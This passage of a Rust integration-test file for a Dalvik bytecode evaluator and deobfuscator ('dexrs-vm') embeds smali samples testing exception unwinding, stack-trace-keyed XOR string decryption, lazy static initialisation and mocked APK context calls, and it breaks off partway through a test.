//! Integration tests for Phases V2 & V3 of `dexrs-vm` (`docs/VM.md` §2–§3):
//!
//! - Exception handling & `try/catch` unwinding (same-frame, cross-frame, subtype vs catch-all,
//!   deterministic runtime traps & JDK exceptions, `PureFold` caught success + uncaught refusal,
//!   `Sandbox` `EvalStatus::Threw` with stack trace & line numbers).
//! - Synthetic `StackTraceElement[]` via `Thread.currentThread().getStackTrace()` and
//!   `new Exception().getStackTrace()` (including caller-keyed XOR string decryptors and
//!   `PureFold` soundness without caller context).
//! - `EvalMode::Sandbox` with `StaticStore::LazyMutable` `<clinit>` initialization and
//!   `mutated_statics` export.
//! - User `EvalMock` overrides & read-only `EvalApkContext` (`getPackageName`, `getString`,
//!   `assets.open` with and without a Protocol v2 `JdkSession`).
//! - Protocol v2 `JdkSession` stateful `Obj::Remote` lifecycle, `SessionReply::Threw` caught by
//!   DEX `try/catch`, and RAII `close_session` cleanup on normal return, uncaught exception,
//!   and fuel exhaustion.
//! - Bounded call tracing (`trace_calls`) and strict fuel/depth limits.

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::indexing_slicing,
    clippy::panic,
    clippy::print_stderr,
    clippy::many_single_char_names,
    missing_docs
)]

use std::collections::HashMap;
use std::path::PathBuf;
use std::process::Command;
use std::sync::atomic::{AtomicU64, AtomicUsize, Ordering};
use std::sync::{Mutex, OnceLock};

use dexrs_container::{Artifact, Bytes};
use dexrs_ir::{Fuel, MethodIr};
use dexrs_model::{ClassSet, InvokeKind, MethodId, Program, Role};
use dexrs_plugin::{
    EvalApkContext, EvalArtifactKind, EvalCallerOverride, EvalEventKind, EvalHttpMock, EvalMock,
    EvalRequest, EvalResponse, EvalStatus, JdkFailure, JdkSession, MemberRef, SessionCall,
    SessionReply, SessionValue, WireArray, WireValue,
};
use dexrs_vm::{
    CallArg, DEFAULT_TRACE_LIMIT, DeobfOptions, DeviceProfile, EvalCx, EvalFacts, Evaluator, Frame,
    HookAction, HookCall, JniBridgeHost, JniVmView, MAX_TRACE_ENTRIES, MemberKey, MethodWire,
    MissingEnv, MissingEnvKind, NativeCall, Reason, Refusal, Returned, RootCall, SandboxHookHost,
    SandboxPolicy, SandboxRequest, SandboxSession, StackFrame, TraceConfig, VmPolicy,
    escape_non_ascii_unicode, eval_sandbox, eval_sandbox_report, unescape_java_unicode,
};

/// Path to `smali-3.0.10.jar` from the local jadx installation.
const JADX_LIB: &str = "/opt/github/jadx/jadx-cli/build/install/jadx/lib";

/// Temporary directory removed on drop.
struct TempDir(PathBuf);

impl TempDir {
    fn new() -> Option<Self> {
        static NEXT: AtomicU64 = AtomicU64::new(0);
        let tmp = std::env::var_os("TMPDIR").map_or_else(std::env::temp_dir, PathBuf::from);
        let dir = tmp.join(format!(
            "dexrs-vm-sandbox-{}-{}",
            std::process::id(),
            NEXT.fetch_add(1, Ordering::Relaxed)
        ));
        std::fs::create_dir_all(&dir).ok()?;
        Some(Self(dir))
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn framework() -> &'static ClassSet {
    static SET: OnceLock<ClassSet> = OnceLock::new();
    SET.get_or_init(|| dexrs_decompile::embedded_framework().expect("embedded framework"))
}

fn assemble(sources: &[(&str, &str)], api: u32) -> Option<Vec<u8>> {
    let lib = std::env::var_os("SMALI_LIB").map_or_else(|| PathBuf::from(JADX_LIB), PathBuf::from);
    if !lib.join("smali-3.0.10.jar").is_file() {
        eprintln!("skipped: no smali-3.0.10.jar in {}", lib.display());
        return None;
    }
    let dir = TempDir::new()?;
    let src = dir.0.join("src");
    std::fs::create_dir_all(&src).ok()?;
    for (name, text) in sources {
        std::fs::write(src.join(name), text).ok()?;
    }
    let out = dir.0.join("classes.dex");
    let run = Command::new("java")
        .arg("-cp")
        .arg(format!("{}/*", lib.display()))
        .arg("com.android.tools.smali.smali.Main")
        .args(["a", "--api", &api.to_string(), "-o"])
        .arg(&out)
        .arg(&src)
        .output();
    match run {
        Ok(o) if o.status.success() && out.is_file() => std::fs::read(&out).ok(),
        Ok(o) => panic!("smali failed: {}", String::from_utf8_lossy(&o.stderr)),
        Err(e) => {
            eprintln!("skipped: java cannot run: {e}");
            None
        }
    }
}

fn with_smali<R>(sources: &[(&str, &str)], f: impl FnOnce(&Program<'_>) -> R) -> Option<R> {
    let bytes = assemble(sources, 26)?;
    let artifact = Artifact::from_bytes("classes.dex", Bytes::from(bytes)).expect("artifact");
    let entries = artifact.dex_entries().expect("entries");
    let mut program = Program::new();
    program.set_framework(framework()).expect("framework");
    for entry in &entries {
        program
            .add_dex_with(
                &entry.to_string(),
                entry.open().expect("dex"),
                Role::Primary,
                entry.is_art_loadable(),
            )
            .expect("add dex");
    }
    program.finish().expect("finish");
    Some(f(&program))
}

fn find_method(p: &Program<'_>, class: &str, name: &str, desc: &str) -> MethodId {
    let s = p.symbols();
    let ty = s
        .lookup_type(class)
        .unwrap_or_else(|| panic!("no class {class}"));
    let n = s
        .lookup_string(name)
        .unwrap_or_else(|| panic!("no string {name}"));
    let pr = s
        .lookup_proto_desc(desc)
        .unwrap_or_else(|| panic!("no proto {desc}"));
    s.find_method(ty, n, pr)
        .unwrap_or_else(|| panic!("no method {class}->{name}{desc}"))
}

fn lift_fn<'p>(p: &'p Program<'p>) -> impl Fn(MethodId, &mut Fuel) -> Option<MethodIr> + Sync + 'p {
    move |m: MethodId, fuel: &mut Fuel| dexrs_lift::lift_method(p, m, fuel).ok()
}

fn wire_text(w: &WireValue) -> String {
    match w {
        WireValue::String(u) => String::from_utf16(u).expect("valid utf-16"),
        other => panic!("expected WireValue::String, got {other:?}"),
    }
}

fn base_req(method: MethodId, args: Vec<WireValue>) -> EvalRequest {
    EvalRequest {
        method,
        args,
        mocks: Vec::new(),
        max_fuel: 200_000,
        max_depth: 32,
        use_jdk_helper: false,
        trace_calls: false,
        caller: None,
    }
}

// =========================================================================
// 1. Exception Handling & try/catch Unwinding (PureFold + Sandbox)
// =========================================================================

const EXCEPTIONS_SMALI: &str = r#".class public Ltest/Exceptions;
.super Ljava/lang/Object;
.source "Exceptions.java"

.method public static catchDivZero()Ljava/lang/String;
    .registers 3
    const/4 v0, 0x1
    const/4 v1, 0x0
    :try_start
    .line 10
    div-int v2, v0, v1
    :try_end
    .catch Ljava/lang/ArithmeticException; {:try_start .. :try_end} :handler
    const-string v0, "unreachable"
    return-object v0
    :handler
    move-exception v0
    const-string v0, "div0-caught"
    return-object v0
.end method

.method public static catchNpe()Ljava/lang/String;
    .registers 2
    const/4 v0, 0x0
    :try_start
    array-length v1, v0
    :try_end
    .catch Ljava/lang/NullPointerException; {:try_start .. :try_end} :handler
    const-string v0, "nope"
    return-object v0
    :handler
    move-exception v0
    const-string v0, "npe-caught"
    return-object v0
.end method

.method public static catchAioobe()I
    .registers 3
    const/4 v0, 0x2
    new-array v0, v0, [I
    const/4 v1, 0x5
    :try_start
    aget v2, v0, v1
    :try_end
    .catch Ljava/lang/ArrayIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    return v2
    :handler
    move-exception v0
    const/16 v0, 0x2a
    return v0
.end method

.method public static catchNegArraySize()I
    .registers 2
    const/4 v0, -0x3
    :try_start
    new-array v1, v0, [B
    :try_end
    .catch Ljava/lang/NegativeArraySizeException; {:try_start .. :try_end} :handler
    const/4 v0, 0x0
    return v0
    :handler
    move-exception v0
    const/16 v0, 0x7
    return v0
.end method

.method public static catchClassCast()I
    .registers 2
    const-string v0, "hello"
    :try_start
    check-cast v0, Ljava/lang/Integer;
    :try_end
    .catch Ljava/lang/ClassCastException; {:try_start .. :try_end} :handler
    const/4 v0, 0x0
    return v0
    :handler
    move-exception v0
    const/16 v0, 0x9
    return v0
.end method

.method public static catchExplicitThrow()Ljava/lang/String;
    .registers 2
    :try_start
    new-instance v0, Ljava/lang/IllegalArgumentException;
    const-string v1, "boom-msg"
    invoke-direct {v0, v1}, Ljava/lang/IllegalArgumentException;-><init>(Ljava/lang/String;)V
    throw v0
    :try_end
    .catch Ljava/lang/RuntimeException; {:try_start .. :try_end} :handler
    :handler
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static catchThrowNull()Ljava/lang/String;
    .registers 2
    const/4 v0, 0x0
    :try_start
    throw v0
    :try_end
    .catch Ljava/lang/NullPointerException; {:try_start .. :try_end} :handler
    :handler
    move-exception v0
    const-string v0, "throw-null-npe"
    return-object v0
.end method

.method public static catchJdkNfe()Ljava/lang/String;
    .registers 2
    const-string v0, "not-a-number"
    :try_start
    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I
    move-result v1
    :try_end
    .catch Ljava/lang/NumberFormatException; {:try_start .. :try_end} :handler
    const-string v0, "parsed"
    return-object v0
    :handler
    move-exception v0
    const-string v0, "nfe-caught"
    return-object v0
.end method

.method public static catchJdkSioobe()Ljava/lang/String;
    .registers 3
    const-string v0, "hi"
    const/16 v1, 0x9
    :try_start
    invoke-virtual {v0, v1}, Ljava/lang/String;->charAt(I)C
    move-result v2
    :try_end
    .catch Ljava/lang/StringIndexOutOfBoundsException; {:try_start .. :try_end} :handler
    const-string v0, "ok"
    return-object v0
    :handler
    move-exception v0
    const-string v0, "sioobe-caught"
    return-object v0
.end method

.method public static innerThrowNfe()Ljava/lang/String;
    .registers 2
    .line 50
    new-instance v0, Ljava/lang/NumberFormatException;
    const-string v1, "inner-bad-num"
    invoke-direct {v0, v1}, Ljava/lang/NumberFormatException;-><init>(Ljava/lang/String;)V
    .line 51
    throw v0
.end method

.method public static middleWrongCatch()Ljava/lang/String;
    .registers 2
    :try_start
    .line 60
    invoke-static {}, Ltest/Exceptions;->innerThrowNfe()Ljava/lang/String;
    move-result-object v0
    :try_end
    .catch Ljava/lang/NullPointerException; {:try_start .. :try_end} :npe
    return-object v0
    :npe
    move-exception v0
    const-string v0, "wrong-npe"
    return-object v0
.end method

.method public static outerCrossFrameCatch()Ljava/lang/String;
    .registers 2
    :try_start
    .line 70
    invoke-static {}, Ltest/Exceptions;->middleWrongCatch()Ljava/lang/String;
    move-result-object v0
    :try_end
    .catch Ljava/lang/IllegalArgumentException; {:try_start .. :try_end} :iae
    .catchall {:try_start .. :try_end} :all
    return-object v0
    :iae
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :all
    move-exception v0
    const-string v0, "catchall"
    return-object v0
.end method

.method public static catchPriorityOrder(Z)Ljava/lang/String;
    .registers 3
    :try_start
    if-eqz p0, :other
    new-instance v0, Ljava/lang/NumberFormatException;
    invoke-direct {v0}, Ljava/lang/NumberFormatException;-><init>()V
    throw v0
    :other
    new-instance v0, Ljava/lang/NullPointerException;
    invoke-direct {v0}, Ljava/lang/NullPointerException;-><init>()V
    throw v0
    :try_end
    .catch Ljava/lang/IllegalArgumentException; {:try_start .. :try_end} :iae
    .catchall {:try_start .. :try_end} :all
    :iae
    move-exception v0
    const-string v0, "typed-iae"
    return-object v0
    :all
    move-exception v0
    const-string v0, "fallback-catchall"
    return-object v0
.end method

.method public static uncaughtChain()Ljava/lang/String;
    .registers 1
    .line 99
    invoke-static {}, Ltest/Exceptions;->middleWrongCatch()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn same_frame_and_cross_frame_exceptions_in_pure_fold_and_sandbox() {
    with_smali(&[("Exceptions.smali", EXCEPTIONS_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions {
            min_sdk: 21,
            ..DeobfOptions::default()
        };
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);

        let run_pure = |ev: &mut Evaluator<'_, '_>, name: &str, desc: &str, args: Vec<CallArg>| {
            let m = find_method(p, "Ltest/Exceptions;", name, desc);
            let call = RootCall {
                site: m,
                kind: InvokeKind::Static,
                method: m,
                args,
            };
            ev.call(&call, &mut Fuel::new(200_000))
        };

        // All deterministic caught exceptions fold cleanly in PureFold!
        for (name, expected) in [
            ("catchDivZero", "div0-caught"),
            ("catchNpe", "npe-caught"),
            ("catchExplicitThrow", "boom-msg"),
            ("catchThrowNull", "throw-null-npe"),
            ("catchJdkNfe", "nfe-caught"),
            ("catchJdkSioobe", "sioobe-caught"),
            ("outerCrossFrameCatch", "inner-bad-num"),
        ] {
            let out = run_pure(&mut ev, name, "()Ljava/lang/String;", vec![]);
            match out.result {
                Ok(Returned::Value { value, .. }) => {
                    assert_eq!(wire_text(&value), expected, "{name}");
                }
                other => panic!("{name} failed in PureFold: {other:?}"),
            }
        }

        for (name, expected) in [
            ("catchAioobe", 42),
            ("catchNegArraySize", 7),
            ("catchClassCast", 9),
        ] {
            let out = run_pure(&mut ev, name, "()I", vec![]);
            match out.result {
                Ok(Returned::Value { value, .. }) => {
                    assert_eq!(value, WireValue::Int(expected), "{name}");
                }
                other => panic!("{name} failed in PureFold: {other:?}"),
            }
        }

        // Subtype vs catch-all priority order.
        let typed = run_pure(
            &mut ev,
            "catchPriorityOrder",
            "(Z)Ljava/lang/String;",
            vec![CallArg::new(WireValue::Boolean(true))],
        );
        let Ok(Returned::Value { value, .. }) = typed.result else {
            panic!("typed catch failed: {typed:?}");
        };
        assert_eq!(wire_text(&value), "typed-iae");

        let catchall = run_pure(
            &mut ev,
            "catchPriorityOrder",
            "(Z)Ljava/lang/String;",
            vec![CallArg::new(WireValue::Boolean(false))],
        );
        let Ok(Returned::Value { value, .. }) = catchall.result else {
            panic!("catchall failed: {catchall:?}");
        };
        assert_eq!(wire_text(&value), "fallback-catchall");

        // Soundness: an UNCAUGHT exception in PureFold STILL returns Refusal(Reason::Throws)!
        let uncaught_pure = run_pure(&mut ev, "uncaughtChain", "()Ljava/lang/String;", vec![]);
        let Err(refusal) = uncaught_pure.result else {
            panic!("uncaught should refuse in PureFold: {uncaught_pure:?}");
        };
        assert_eq!(refusal.reason, Reason::Throws);

        // In Sandbox mode, the exact same uncaught exception returns EvalStatus::Threw
        // with class, message, and full formatted stack trace including file & line numbers!
        let m_uncaught = find_method(
            p,
            "Ltest/Exceptions;",
            "uncaughtChain",
            "()Ljava/lang/String;",
        );
        let resp = eval_sandbox(p, &lift, None, None, &base_req(m_uncaught, vec![]));
        assert_eq!(resp.status, EvalStatus::Threw);
        assert_eq!(
            resp.threw_class.as_deref(),
            Some("Ljava/lang/NumberFormatException;")
        );
        assert_eq!(resp.threw_message.as_deref(), Some("inner-bad-num"));
        assert_eq!(resp.stack_trace.len(), 3);
        assert_eq!(
            &*resp.stack_trace[0],
            "test.Exceptions.innerThrowNfe(Exceptions.java:50)"
        );
        assert_eq!(
            &*resp.stack_trace[1],
            "test.Exceptions.middleWrongCatch(Exceptions.java:60)"
        );
        assert_eq!(
            &*resp.stack_trace[2],
            "test.Exceptions.uncaughtChain(Exceptions.java:99)"
        );
    })
    .expect("smali test ran");
}

// =========================================================================
// 2. Synthetic StackTraceElement[] Caller-Keyed XOR Decryptor
// =========================================================================

const STACK_DECRYPT_SMALI: &str = r#".class public Ltest/StackXor;
.super Ljava/lang/Object;
.source "StackXor.java"

# Decrypts `enc` by XORing each char with the hashCode of the caller's class name
# obtained from `new Exception().getStackTrace()[1].getClassName()`.
.method public static decryptViaException([C)Ljava/lang/String;
    .registers 6
    .line 12
    new-instance v0, Ljava/lang/Exception;
    invoke-direct {v0}, Ljava/lang/Exception;-><init>()V
    invoke-virtual {v0}, Ljava/lang/Throwable;->getStackTrace()[Ljava/lang/StackTraceElement;
    move-result-object v0
    const/4 v1, 0x1
    aget-object v0, v0, v1
    invoke-virtual {v0}, Ljava/lang/StackTraceElement;->getClassName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/String;->hashCode()I
    move-result v1
    and-int/lit16 v1, v1, 0xff

    array-length v2, p0
    new-array v3, v2, [C
    const/4 v4, 0x0
    :loop
    if-ge v4, v2, :done
    aget-char v0, p0, v4
    xor-int/2addr v0, v1
    int-to-char v0, v0
    aput-char v0, v3, v4
    add-int/lit8 v4, v4, 0x1
    goto :loop
    :done
    new-instance v0, Ljava/lang/String;
    invoke-direct {v0, v3}, Ljava/lang/String;-><init>([C)V
    return-object v0
.end method

# Decrypts `enc` by reading `Thread.currentThread().getStackTrace()[2]` (0=Thread.getStackTrace,
# 1=decryptViaThread, 2=caller) and XORing with `className.length() ^ methodName.length() ^ lineNumber`.
.method public static decryptViaThread([C)Ljava/lang/String;
    .registers 7
    .line 35
    invoke-static {}, Ljava/lang/Thread;->currentThread()Ljava/lang/Thread;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Thread;->getStackTrace()[Ljava/lang/StackTraceElement;
    move-result-object v0
    const/4 v1, 0x2
    aget-object v0, v0, v1
    invoke-virtual {v0}, Ljava/lang/StackTraceElement;->getClassName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/String;->length()I
    move-result v1
    invoke-virtual {v0}, Ljava/lang/StackTraceElement;->getMethodName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/String;->length()I
    move-result v2
    xor-int/2addr v1, v2
    invoke-virtual {v0}, Ljava/lang/StackTraceElement;->getLineNumber()I
    move-result v2
    xor-int/2addr v1, v2
    and-int/lit16 v1, v1, 0xff

    array-length v2, p0
    new-array v3, v2, [C
    const/4 v4, 0x0
    :loop
    if-ge v4, v2, :done
    aget-char v5, p0, v4
    xor-int/2addr v5, v1
    int-to-char v5, v5
    aput-char v5, v3, v4
    add-int/lit8 v4, v4, 0x1
    goto :loop
    :done
    new-instance v0, Ljava/lang/String;
    invoke-direct {v0, v3}, Ljava/lang/String;-><init>([C)V
    return-object v0
.end method
"#;

#[test]
fn synthetic_stack_trace_caller_keyed_xor_decryptors() {
    with_smali(&[("StackXor.smali", STACK_DECRYPT_SMALI)], |p| {
        let lift = lift_fn(p);
        let caller_class = "com.example.SecretCaller";
        let caller_method = "initSecrets";
        let caller_line = 77i32;

        // Compute the exact key for decryptViaException:
        let mut h = 0i32;
        for u in caller_class.encode_utf16() {
            h = h.wrapping_mul(31).wrapping_add(i32::from(u));
        }
        let key_exc = (h & 0xff) as u16;
        let plain1 = "super-secret-api-key";
        let enc1: Vec<u16> = plain1.encode_utf16().map(|c| c ^ key_exc).collect();

        // Compute the exact key for decryptViaThread:
        let key_thr =
            ((caller_class.len() as i32) ^ (caller_method.len() as i32) ^ caller_line) & 0xff;
        let plain2 = "thread-stack-secret";
        let enc2: Vec<u16> = plain2
            .encode_utf16()
            .map(|c| c ^ (key_thr as u16))
            .collect();

        let m_exc = find_method(
            p,
            "Ltest/StackXor;",
            "decryptViaException",
            "([C)Ljava/lang/String;",
        );
        let m_thr = find_method(
            p,
            "Ltest/StackXor;",
            "decryptViaThread",
            "([C)Ljava/lang/String;",
        );

        // 1. PureFold WITHOUT caller_frame MUST refuse with Reason::Unmodelled (soundness!).
        let facts = EvalFacts::new();
        let opts = DeobfOptions {
            min_sdk: 21,
            ..DeobfOptions::default()
        };
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);
        let call_exc = RootCall {
            site: m_exc,
            kind: InvokeKind::Static,
            method: m_exc,
            args: vec![CallArg::new(WireValue::Array(WireArray::Char(
                enc1.clone(),
            )))],
        };
        assert_eq!(
            ev.call(&call_exc, &mut Fuel::new(200_000))
                .result
                .unwrap_err()
                .reason,
            Reason::Unmodelled
        );
        let call_thr = RootCall {
            site: m_thr,
            kind: InvokeKind::Static,
            method: m_thr,
            args: vec![CallArg::new(WireValue::Array(WireArray::Char(
                enc2.clone(),
            )))],
        };
        assert_eq!(
            ev.call(&call_thr, &mut Fuel::new(200_000))
                .result
                .unwrap_err()
                .reason,
            Reason::Unmodelled
        );

        // 2. PureFold WITH caller_frame but default policy (`allow_synthetic_stack_trace = false`)
        //    MUST STILL refuse both (M6).
        ev.set_caller_frame(Some(StackFrame::new(
            "Lcom/example/SecretCaller;",
            caller_method,
            Some("SecretCaller.java".into()),
            caller_line,
        )));
        assert_eq!(
            ev.call(&call_exc, &mut Fuel::new(200_000))
                .result
                .unwrap_err()
                .reason,
            Reason::Unmodelled
        );
        assert_eq!(
            ev.call(&call_thr, &mut Fuel::new(200_000))
                .result
                .unwrap_err()
                .reason,
            Reason::Unmodelled
        );

        // 3. PureFold WITH caller_frame AND `allow_synthetic_stack_trace = true`:
        //    - `Throwable.getStackTrace()` folds identically on ART and JVM.
        //    - `Thread.getStackTrace()` STILL refuses in PureFold (ART has VMStack at index 0).
        let mut pf_stack = VmPolicy::pure_fold();
        pf_stack.allow_synthetic_stack_trace = true;
        ev.set_policy(pf_stack);
        let Ok(Returned::Value { value, .. }) = ev.call(&call_exc, &mut Fuel::new(200_000)).result
        else {
            panic!(
                "decryptViaException should fold with caller_frame + allow_synthetic_stack_trace"
            );
        };
        assert_eq!(wire_text(&value), plain1);

        assert_eq!(
            ev.call(&call_thr, &mut Fuel::new(200_000))
                .result
                .unwrap_err()
                .reason,
            Reason::Platform,
            "Thread.getStackTrace must refuse in PureFold due to ART vs JVM frame layout"
        );

        // 4. Sandbox mode with EvalCallerOverride succeeds for both!
        let caller_override = EvalCallerOverride {
            class_name: caller_class.into(),
            method_name: caller_method.into(),
            file_name: Some("SecretCaller.java".into()),
            line_number: caller_line,
        };
        let mut req1 = base_req(m_exc, vec![WireValue::Array(WireArray::Char(enc1))]);
        req1.caller = Some(caller_override.clone());
        let resp1 = eval_sandbox(p, &lift, None, None, &req1);
        assert_eq!(resp1.status, EvalStatus::Returned);
        assert_eq!(wire_text(resp1.value.as_ref().unwrap()), plain1);

        let mut req2 = base_req(m_thr, vec![WireValue::Array(WireArray::Char(enc2))]);
        req2.caller = Some(caller_override);
        let resp2 = eval_sandbox(p, &lift, None, None, &req2);
        assert_eq!(resp2.status, EvalStatus::Returned);
        assert_eq!(wire_text(resp2.value.as_ref().unwrap()), plain2);
    })
    .expect("smali test ran");
}

// =========================================================================
// 3. LazyMutable <clinit> + mutated_statics
// =========================================================================

const CLINIT_SMALI: &str = r#".class public Ltest/LazyTable;
.super Ljava/lang/Object;

.field public static TABLE:[I
.field public static COUNT:I
.field public static UNTOUCHED:I = 0x55
.field public static LAST:Ljava/lang/String;

.method static constructor <clinit>()V
    .registers 3
    # Build TABLE = [10, 20, 30] and invoke a re-entrant helper during <clinit>
    const/4 v0, 0x3
    new-array v0, v0, [I
    const/4 v1, 0x0
    const/16 v2, 0xa
    aput v2, v0, v1
    const/4 v1, 0x1
    const/16 v2, 0x14
    aput v2, v0, v1
    const/4 v1, 0x2
    const/16 v2, 0x1e
    aput v2, v0, v1
    sput-object v0, Ltest/LazyTable;->TABLE:[I
    invoke-static {}, Ltest/LazyTable;->bumpCount()V
    return-void
.end method

.method private static bumpCount()V
    .registers 1
    sget v0, Ltest/LazyTable;->COUNT:I
    add-int/lit8 v0, v0, 0x1
    sput v0, Ltest/LazyTable;->COUNT:I
    return-void
.end method

.method public static compute(I)I
    .registers 3
    # Access TABLE (triggers <clinit> lazily once), bump COUNT again, store LAST, read UNTOUCHED
    sget-object v0, Ltest/LazyTable;->TABLE:[I
    aget v0, v0, p0
    invoke-static {}, Ltest/LazyTable;->bumpCount()V
    sget v1, Ltest/LazyTable;->UNTOUCHED:I
    add-int/2addr v0, v1
    const-string v1, "done"
    sput-object v1, Ltest/LazyTable;->LAST:Ljava/lang/String;
    return v0
.end method
"#;

#[test]
fn sandbox_lazy_clinit_and_mutated_statics() {
    with_smali(&[("LazyTable.smali", CLINIT_SMALI)], |p| {
        let lift = lift_fn(p);
        let m = find_method(p, "Ltest/LazyTable;", "compute", "(I)I");
        let resp = eval_sandbox(p, &lift, None, None, &base_req(m, vec![WireValue::Int(1)]));
        assert_eq!(resp.status, EvalStatus::Returned);
        // TABLE[1] (20) + UNTOUCHED (0x55 = 85) = 105
        assert_eq!(resp.value, Some(WireValue::Int(105)));

        let mutated: HashMap<&str, &WireValue> = resp
            .mutated_statics
            .iter()
            .map(|c| (&*c.field, &c.value))
            .collect();
        // COUNT was bumped once in <clinit> (re-entrantly!) and once in compute() -> 2
        assert_eq!(
            mutated.get("Ltest/LazyTable;->COUNT:I"),
            Some(&&WireValue::Int(2))
        );
        assert_eq!(
            mutated.get("Ltest/LazyTable;->LAST:Ljava/lang/String;"),
            Some(&&WireValue::string("done"))
        );
        assert_eq!(
            mutated.get("Ltest/LazyTable;->TABLE:[I"),
            Some(&&WireValue::Array(WireArray::Int(vec![10, 20, 30])))
        );
        // Seeded-only field UNTOUCHED was never written by sput -> not in mutated_statics!
        assert!(!mutated.contains_key("Ltest/LazyTable;->UNTOUCHED:I"));
    })
    .expect("smali test ran");
}

// =========================================================================
// 4. EvalMock + EvalApkContext (getPackageName, getString, assets.open)
// =========================================================================

struct FakeApkCtx {
    pkg: String,
    strings: HashMap<u32, String>,
    assets: HashMap<String, Vec<u8>>,
}

impl EvalApkContext for FakeApkCtx {
    fn package_name(&self) -> Option<&str> {
        Some(&self.pkg)
    }

    fn version_code(&self) -> Option<i64> {
        Some(42)
    }

    fn string_resource(&self, res_id: u32) -> Option<String> {
        self.strings.get(&res_id).cloned()
    }

    fn read_asset(&self, path: &str) -> Option<Vec<u8>> {
        self.assets.get(path).cloned()
    }
}

const APK_MOCK_SMALI: &str = r#".class public Ltest/ApkUser;
.super Ljava/lang/Object;

.method public static nativeSecret()Ljava/lang/String;
    .registers 1
    const-string v0, "real-unmocked"
    return-object v0
.end method

.method public static readAll(Landroid/content/Context;)Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # 1. Mocked call
    invoke-static {}, Ltest/ApkUser;->nativeSecret()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 2. Context.getPackageName()
    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 3. Context.getResources().getString(0x7f0e0001)
    invoke-virtual {p0}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v2
    const v3, 0x7f0e0001
    invoke-virtual {v2, v3}, Landroid/content/res/Resources;->getString(I)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 4. Context.getString(0x7f0e0002)
    const v3, 0x7f0e0002
    invoke-virtual {p0, v3}, Landroid/content/Context;->getString(I)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 5. Context.getAssets().open("key.bin") -> read bytes into buffer
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v2
    const-string v3, "key.bin"
    invoke-virtual {v2, v3}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v2
    const/4 v3, 0x4
    new-array v3, v3, [B
    invoke-virtual {v2, v3}, Ljava/io/InputStream;->read([B)I
    move-result v4
    new-instance v2, Ljava/lang/String;
    const/4 v5, 0x0
    invoke-direct {v2, v3, v5, v4}, Ljava/lang/String;-><init>([BII)V
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static readAssetByteByByte(Landroid/content/Context;)Ljava/lang/String;
    .registers 4
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v0
    const-string v1, "key.bin"
    invoke-virtual {v0, v1}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    :loop
    invoke-virtual {v0}, Ljava/io/InputStream;->read()I
    move-result v2
    if-ltz v2, :done
    int-to-char v2, v2
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn sandbox_mocks_and_apk_context_hooks() {
    with_smali(&[("ApkUser.smali", APK_MOCK_SMALI)], |p| {
        let lift = lift_fn(p);
        let mut strings = HashMap::new();
        strings.insert(0x7f0e_0001, "res-one".to_owned());
        strings.insert(0x7f0e_0002, "res-two".to_owned());
        let mut assets = HashMap::new();
        assets.insert("key.bin".to_owned(), b"ABCD".to_vec());
        let ctx = FakeApkCtx {
